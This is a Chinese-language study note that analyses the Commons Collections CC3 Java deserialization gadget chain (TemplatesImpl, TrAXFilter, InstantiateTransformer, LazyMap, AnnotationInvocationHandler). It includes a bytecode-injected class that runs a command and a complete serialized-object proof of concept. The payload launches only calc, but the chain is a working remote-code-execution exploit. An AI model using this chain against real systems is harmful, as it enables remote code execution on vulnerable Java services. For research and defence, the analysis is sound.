---
title: "cc3"
slug: mcak5fhgy9kudq15
doc_id: 260586073
category: "漏洞研究"
path: "漏洞研究 / 组件 / cc链"
created: 2026-03-11 00:07
updated: 2026-03-20 01:40
words: 10097
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/mcak5fhgy9kudq15
---
# 利用链分析
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773187725936-31bf9907-e4e8-436d-be8d-499572d667f5.png)

## 调用流程分析
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773188447104-2b52f7af-3bf7-4500-bda9-ba4437e62c2c.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773188381469-bc85687f-42da-4564-80a5-a1c0a65ac4ef.png)

查找defineClass方法，可以看到这是一个default方法，只能在本包中调用，继续查找调用直到找到public

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773188639607-2d33adfc-d319-4d23-8a3a-a37ec34c5915.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773188696791-33c173dd-bc06-4ce3-a841-9b55db54d905.png)

可以看到**<font style="color:#080808;background-color:#ffffff;">getTransletInstance</font>**<font style="color:#080808;background-color:#ffffff;">方法中调用了</font>**<font style="color:#080808;background-color:#ffffff;">newInstance</font>**<font style="color:#080808;background-color:#ffffff;">初始化，继续往下走</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773188822751-4e7f2501-c350-4ce3-81bb-1f84d5b657f0.png)

找到了public修饰的**<font style="color:#080808;background-color:#ffffff;">newTransformer</font>**<font style="color:#080808;background-color:#ffffff;">方法</font>

<font style="color:#080808;background-color:#ffffff;">找到public后，我们需要找到</font>**<font style="color:#080808;background-color:#ffffff;">this._class[this._transletIndex]</font>**<font style="color:#080808;background-color:#ffffff;">赋值点</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773190028472-fb99d60c-24b5-4c28-907f-69dd5c9c3323.png)

<font style="color:rgb(77, 77, 77);">进入defineTransletClasses()方法中发现是加载的字节码赋值的。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773189593466-cf40d4dc-f59d-412c-ac6c-66003bd221bf.png)

现在可以得到部分调用链

```plain
TemplatesImpl.newTransformer()	
      ->TemplatesImpl.getTransletInstance()
            ->TemplatesImpl.defineTransletClasses()
                  ->TemplatesImpl.defineTransletClasses() -> defineClass
                        ->TemplatesImpl.getTransletInstance() -> newInstance
      
```

## 解决前提条件
<font style="color:#080808;background-color:#ffffff;">为了让getTransletInstance能够走到newInstance调用，所以得先解决几个if判断</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773190778180-27269025-fc0a-4877-b200-ad98c367388f.png)

**_name**不能为null，**_class**需要等于null

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773190832709-8c50e86f-85b9-4ac3-8e41-60aaa13b1a20.png)

**<font style="color:#080808;background-color:#ffffff;">_bytecodes</font>**<font style="color:#080808;background-color:#ffffff;">不能为null，</font>**<font style="color:#080808;background-color:#ffffff;">_tfactory</font>**<font style="color:#080808;background-color:#ffffff;">也需要赋值</font>

接下来我们需要通过反射来修改值，来传入我们的恶意字节码

但是，<font style="color:#080808;background-color:#ffffff;">_bytecodes是个二维数组，但defineClass接收的是一维数组</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773191066761-eb85d0af-3093-4703-afa0-df3552ca281c.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773191092205-32cf9559-8160-4e08-b701-7769685988d0.png)<font style="color:rgb(77, 77, 77);">所以我们想的的先用一维数组装入我们的代码，再套一层就是二维数组了。</font>

<font style="color:rgb(77, 77, 77);"></font>

<font style="color:rgb(77, 77, 77);">接下来是</font>**<font style="color:rgb(77, 77, 77);">_tfactory，</font>**<font style="color:rgb(77, 77, 77);">是一个transient属性的值。在 Java 原生序列化机制中，带有 transient 关键字的字段</font>**不会被写入字节流**<font style="color:rgb(77, 77, 77);">。</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773191153139-c0ee6f58-c2be-423c-a83c-2f641b4864e3.png)

为了防止序列化出来**<font style="color:rgb(77, 77, 77);">_tfactory</font>**<font style="color:rgb(77, 77, 77);">为null，TemplatesImpl 重写了 readObject() 方法。当目标服务器反序列化恢复这个对象时，会自动触发它的 readObject()，给</font>**<font style="color:rgb(77, 77, 77);">_tfactory</font>**<font style="color:rgb(77, 77, 77);">赋值。所以在我们的POC中其实并不需要给</font>**<font style="color:rgb(77, 77, 77);">_tfactory</font>**<font style="color:rgb(77, 77, 77);">赋值，网上其他的POC给</font>**<font style="color:rgb(77, 77, 77);">_tfactory</font>**<font style="color:rgb(77, 77, 77);">赋值更多的是作者的习惯（在FastJason/Jackson中需要赋值）</font>![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773191200163-f713dee1-5639-4d50-a943-150b67b6ba4c.png)

尝试编写POC

本地测试，没有走反序列化流程的话需要给**<font style="color:rgb(77, 77, 77);">_tfactory</font>**<font style="color:rgb(77, 77, 77);">赋值</font>

```plain
public class TestCc3 {

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        Class<? extends TemplatesImpl> clazz = templates.getClass();

        //修改_name
        Field nameField = clazz.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates, "test");

        //修改_bytecodes
        Field bytecodesField = clazz.getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);

        //获取恶意类字节码
        JavaClass rce = new ClassParser(Rce.class.getResourceAsStream("Rce.class"), "Rce").parse();
        byte[][] codes = {rce.getBytes()};
        bytecodesField.set(templates, codes);

        //修改_tfactory
        Field tfactoryField = clazz.getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates, new TransformerFactoryImpl());

        //实例化TemplatesImpl
        templates.newTransformer();

    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773302407356-0c62f5fc-d612-4160-833c-ba0897d0d505.png)

发现报错空指针异常

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773302586744-e5635b58-87d5-4364-bba5-dc7f5b7b41fd.png)

可以看出我们只需要让**<font style="color:#080808;background-color:#ffffff;">superClass.getName().equals(ABSTRACT_TRANSLET)</font>**<font style="color:#080808;background-color:#ffffff;">为true即可</font>

<font style="color:#080808;background-color:#ffffff;">因此我们的恶意代码类也要继承AbstractTranslet类</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773302810511-8b3e5cf8-5cce-4baf-a60e-41dbcdd2b13a.png)

**修改恶意代码**

```plain
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;


public class Rce extends AbstractTranslet {

    static {
        Runtime runtime = Runtime.getRuntime();
        try {
            Process process = runtime.exec("calc");
            process.waitFor();
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {
        
    }
}
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773302914652-40ffdbe8-417c-4db5-a0c8-45b4ecf8e83d.png)



之后我们就需要去触发这个恶意执行链，用cc1来辅助触发也可以，但不符合cc3的理念，严格的cc3链是不能出现<font style="color:#080808;background-color:#ffffff;">InvokerTransformer，因为是InvokerTransformer被加入黑名单了才有的cc3</font>

<font style="color:#080808;background-color:#ffffff;">我们继续寻找调用</font>**<font style="color:rgb(77, 77, 77);">newTransformer()方法</font>**<font style="color:rgb(77, 77, 77);">的位置</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773304032449-3c36297b-8e3b-47a9-8556-b2dca42d7060.png)

但是这个类及它的父类都没有实现序列化接口，<font style="color:rgb(77, 77, 77);">我们想序列化只能从.class入手了。</font>

<font style="color:#080808;background-color:#ffffff;">InstantiateTransformer#transform方法接收一个class对象，并返回这个class对象对应的实例</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773304284974-e70292f0-85c8-4b02-8a78-50cc9c990a84.png)<font style="color:rgb(77, 77, 77);">我们需要利用InstantiateTransformer来实例化TrAXFilter类，</font>

```java
InstantiateTransformer instantiateTransformer = new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates});
 
instantiateTransformer.transforem(TrAXFileter.class)
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1773305819780-dd584bbc-a8d2-467d-bc88-8ae5aeaef626.png)

确保参数类型是Templates

## 完整POC
```java
package moon5.fun.deser.cc3;

import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TrAXFilter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InstantiateTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;

import javax.xml.transform.Templates;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.util.HashMap;
import java.util.Map;

public class TestCc3 {

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        Class<? extends TemplatesImpl> clazz = templates.getClass();

        //修改_name
        Field nameField = clazz.getDeclaredField("_name");
        nameField.setAccessible(true);
        nameField.set(templates, "test");

        //修改_bytecodes
        Field bytecodesField = clazz.getDeclaredField("_bytecodes");
        bytecodesField.setAccessible(true);

        //获取恶意类字节码
        JavaClass rce = new ClassParser(Rce.class.getResourceAsStream("Rce.class"), "Rce").parse();
        byte[][] codes = {rce.getBytes()};
        bytecodesField.set(templates, codes);

        //修改_tfactory
        Field tfactoryField = clazz.getDeclaredField("_tfactory");
        tfactoryField.setAccessible(true);
        tfactoryField.set(templates, new TransformerFactoryImpl());

//        templates.newTransformer();

        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(
                        new Class[]{Templates.class},
                        new Object[]{templates}
                )
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

        HashMap<Object, Object> hashMap = new HashMap<>();
        Map decorate = LazyMap.decorate(hashMap, chainedTransformer);

        Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> constructor = aClass.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);
        InvocationHandler handler1 = (InvocationHandler) constructor.newInstance(Target.class, decorate);
        Map handlerMap = (Map) Proxy.newProxyInstance(
                Map.class.getClassLoader(),
                decorate.getClass().getInterfaces(),
                handler1
        );
        InvocationHandler handler2 = (InvocationHandler) constructor.newInstance(Target.class, handlerMap);

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        ObjectOutputStream os = new ObjectOutputStream(bos);
        os.writeObject(handler2);
        os.flush();
        os.close();
        byte[] code = bos.toByteArray();

        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(code));
        ois.readObject();
    }
}

```
